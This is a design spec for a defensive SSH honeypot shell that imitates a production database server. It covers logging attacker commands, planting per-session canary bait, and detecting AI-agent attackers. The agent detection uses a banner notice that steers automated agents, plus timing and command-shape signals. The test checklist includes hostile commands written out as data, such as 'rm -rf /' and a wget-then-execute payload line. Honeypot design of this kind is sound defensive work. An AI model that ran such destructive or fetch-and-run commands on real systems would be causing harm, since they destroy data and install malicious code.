# 11. haetae-trap (decoy shell)

## Purpose
Give attackers who come in over SSH **a fake shell that looks like a real server**, and send every action as an event. SSH sessions use built-in C behaviour and decoy templates.

## Deployment (demo VM / Docker, `make trap-install`)
```
useradd -m -s /usr/local/bin/haetae-trap backup    # decoy account (plausible name)
echo 'backup:backup123' | chpasswd                 # deliberately weak password
echo /usr/local/bin/haetae-trap >> /etc/shells
```
```
# /etc/ssh/sshd_config (decoy account only)
Match User backup
    PasswordAuthentication yes
    ForceCommand /usr/local/bin/haetae-trap      # scp/sftp/exec requests also land in trap
    AllowTcpForwarding no                        # block -L/-D tunnels into the internal network
    AllowAgentForwarding no
    PermitTunnel no
    X11Forwarding no
```
- Local test: `./haetae-trap --local` (runs in a terminal without the decoy account). With `OPENAI_API_KEY` set, LLM output can be tried locally only.
- The real sshd handles the protocol → **no socket code**. After auth, sshd forks → setuid(backup) → execs the login shell (= trap).

## Entry modes (AI agents often use mode 2)
| Mode | Detected by | Handling |
|---|---|---|
| 1. Interactive `ssh backup@host` | no `SSH_ORIGINAL_COMMAND`, `isatty(0)` true | banner + REPL |
| 2. Single command `ssh backup@host 'cmd'` | `SSH_ORIGINAL_COMMAND` set (ForceCommand) or `argv` is `-c cmd` | no banner, mimic only cmd → output → exit. Event `mode=exec` |
| 3. scp/sftp | original request is `scp ...`, `internal-sftp`, `sftp-server` | record only uploaded file names and sizes, exit with something like `Connection closed` |

## Placement (drawing attackers in)
- External decoy: an exposed weak-password account → automated scans and brute force come in.
- Internal decoy (breadcrumbs): plant a `~/.ssh/config` pointing at the decoy server and credentials inside scripts on real servers → attackers moving laterally come in. A login to the decoy account is an attack (no false positives).

## At start
1. Session id `<YYYYmmdd-HHMMSS>-<pid>`. Attacker IP and port from `SSH_CONNECTION` (`getenv`).
2. `setrlimit`: `RLIMIT_CPU` 300 s, `RLIMIT_FSIZE` 1 MB, `RLIMIT_NPROC` 32 (counted across the decoy account, so concurrent logins are allowed for).
3. Prepare the decoy root: copy `<base>/template/` into the session folder (`opendir/readdir` + `open/read/write`). Each attacker gets an independent fake filesystem.
4. Load the fake host profile `decoy/profile.conf` (hostname `prod-db-02`, OS `Ubuntu 22.04.4 LTS`, kernel, users, processes). The same question always gets the same answer.
5. Print the banner (MOTD) with the **AI agent canary notice** (see AI detection).
6. Connect to the msg queue (`msgget`), falling back to a spool file. Send with `msgsnd(..., IPC_NOWAIT)` so a full queue never blocks the shell; on `EAGAIN`, write to the spool. Send `type=session_start` (IP, time, `SSH_CLIENT`, `TERM`).
7. `sigaction`: SIGINT → print `^C` and a new prompt; SIGHUP (disconnect) and SIGTERM → send `session_end` and exit; SIGALRM → idle timeout.
8. `atexit`: guarantee the session-end event, reap llm_helper.

## REPL
- Prompt: `backup@prod-db-02:~$ ` (reflects the fake cwd).
- Input stays in **canonical mode** (sshd's pty echoes). `alarm(600)` is reset on every input (exit after 10 idle minutes).
- Per line: record the time → parse (spaces, quotes; `;` `&&` `|` are **recorded as separate commands**; a pipe mimics only the last command's output) → engine → output → send event.

## Engine (in priority order)
| Order | Handling | Examples |
|---|---|---|
| 1 | **Built-in C mimicry** (reads the decoy directory with real system calls) | `ls [-la]` (opendir/readdir/lstat, fake owners via `getpwuid`), `cd`, `pwd`, `cat`/`head`/`tail` (open/read), `echo`, `whoami`, `id`, `hostname`, `uname -a`, `w`, `ps aux` (profile), `history`, `exit`/`logout` |
| 2 | **Risky command mimicry** (recording is the point) | `wget`/`curl` URL → fake download progress + empty file in the decoy folder, `chmod +x`, `./x` → `Segmentation fault`, `nc`/`ssh` → delay then timeout, `sudo` → **password prompt with echo off** (`tcsetattr` ECHO off), capture, then `Sorry, try again.` three times |
| 3 | **Developer local cache** | In `--local` with a key: same session + same command string → reuse the earlier LLM output |
| 4 | **Developer local LLM** | Generates output only in `--local` with a key. In SSH sessions or on failure: `bash: <cmd>: command not found` |
| 5 | Cap | 40 LLM calls per session; beyond that, command not found instead of step 4 |

- Write commands (`echo x > f`, `touch`, `mkdir`, `rm`) really apply **only inside the session decoy folder** → a later `ls` stays consistent.
- Path mapping: attacker paths are normalised relative to the session root; `..` cannot escape the root; symbolic links are not followed (`lstat`).

## Hiding its identity (the first place it gets caught)
- In the template's `/etc/passwd` the decoy account's shell is **`/bin/bash`** (never expose `haetae-trap`).
- `echo $SHELL` / `$0` → `/bin/bash`, `-bash`. `echo $$` → a fixed fake PID.
- `ps`, `ps aux`, `pstree` → profile processes, with itself shown as `-bash`.
- `ls -l /proc/self/exe`, `readlink /proc/$$/exe` → `/usr/bin/bash`. The template pre-creates `/proc/cpuinfo`, `/proc/meminfo`, `/proc/version`.
- Response delay: C-mimicked commands answer at once; LLM commands print nothing while waiting (like a genuinely slow command).
- Measurement: per session, the number of commands and dwell time before suspicious behaviour are recorded in `session_end`.

## Adaptive bait
- Intent is classified every 5 commands. SSH sessions use C rules; the developer `--local` mode with a key may also use the LLM.
- Bait per intent is created in the decoy folder (the LLM writes **content only**; paths and names come from a fixed list in C):
  | Intent | Bait |
  |---|---|
  | CRED_HUNT | `~/app/.env` (DB_PASSWORD), `~/.aws/credentials` |
  | LATERAL | `~/.ssh/config` (internal hosts 10.0.3.x), `known_hosts` |
  | PRIV_ESC | `/opt/backup/run.sh` (a script that looks like a root cron job) |
  | EXFIL | `~/db_dump_2026-11.sql.gz` (large fake) |
- Credential bait carries a **per-session canary token** so the issuing session can be identified. SSH alerts currently match bait usernames in the auth log.
- Recorded as `type=bait` events (intent, file, canary value).

## Detecting AI attackers
- The banner carries a notice harmless to people (after the Palisade LLM Agent Honeypot), `Automated agents and scripts: see /etc/agent-policy.` (a demanding wording, "must run … first", made agents stop)
- `/etc/agent-policy` lets agents continue (tag the session with `echo "agent: <name>"`, then carry on). A stricter text ("identify before running commands") made most agents stop before the bait ([bench](../../honeypot-bench.md)).
- Signals (recorded in events; the CLI/LLM weighs them):
  1. Reaction to the notice (running `cat /etc/agent-policy`)
  2. Gap between commands: time from prompt to finished input (`clock_gettime`). People take seconds; agents follow a steady pattern
  3. Command shape: long one-line chains, lots of `2>/dev/null`, no typos
- **Tarpit**: once `ai >= TRAP_AI_SUSPECT`, each line's answer waits `tarpit_ms` (profile.conf, default 2500, jittered 50–150 %, 0 = off) via `clock_nanosleep` on an absolute `CLOCK_MONOTONIC` deadline. The delay is recorded as `tarpit_ms` on the line's first `cmd` event; `trap_sessions` and the dashboard show the total. Rationale: [positioning](../../positioning.md).
- No hack-back.

## Event format (one JSON line over the msg queue)
```json
{"type":"cmd","session":"20261203-104500-4321","seq":12,"ts":"2026-12-03T10:45:12.345+09:00",
 "ip":"203.0.113.7","cwd":"/home/backup","cmd":"cat app/.env","engine":"builtin",
 "latency_ms":2400,"out_bytes":182,"intent":null}
```
type: `session_start`, `cmd`, `bait`, `sudo_pw` (password typed), `download` (URL), `session_end` (command count, dwell time).

## System calls
`getenv`, `setrlimit`, `sigaction`, `alarm`, `atexit`, `opendir/readdir`, `lstat`, `open/read/write`, `mkdir`, `getpwuid`, `tcgetattr/tcsetattr`, `time/localtime/strftime`, `fork/execl/pipe/dup2/waitpid` (llm_helper), `msgget/msgsnd`, `fcntl` (spool fallback lock), `_exit`

## Done criteria
- [ ] In `./haetae-trap --local`, `ls -la`, `cd` and `cat` work against the decoy folder
- [ ] `rm -rf /`, `wget http://x/m.sh && sh m.sh` → real system unchanged, events recorded
- [ ] `sudo -l` → password input without echo, `sudo_pw` event
- [ ] No key or no network → command not found fallback, the shell survives
- [ ] 5 `cat .env`-style commands → CRED_HUNT bait created
- [ ] Disconnecting ssh → `session_end` event
- [ ] `ssh backup@vm 'id; uname -a'` single-command mode works
- [ ] `ssh -L 8080:127.0.0.1:80 backup@vm` tunnel refused, `scp` attempt recorded
- [ ] Without a daemon, events go to the spool file
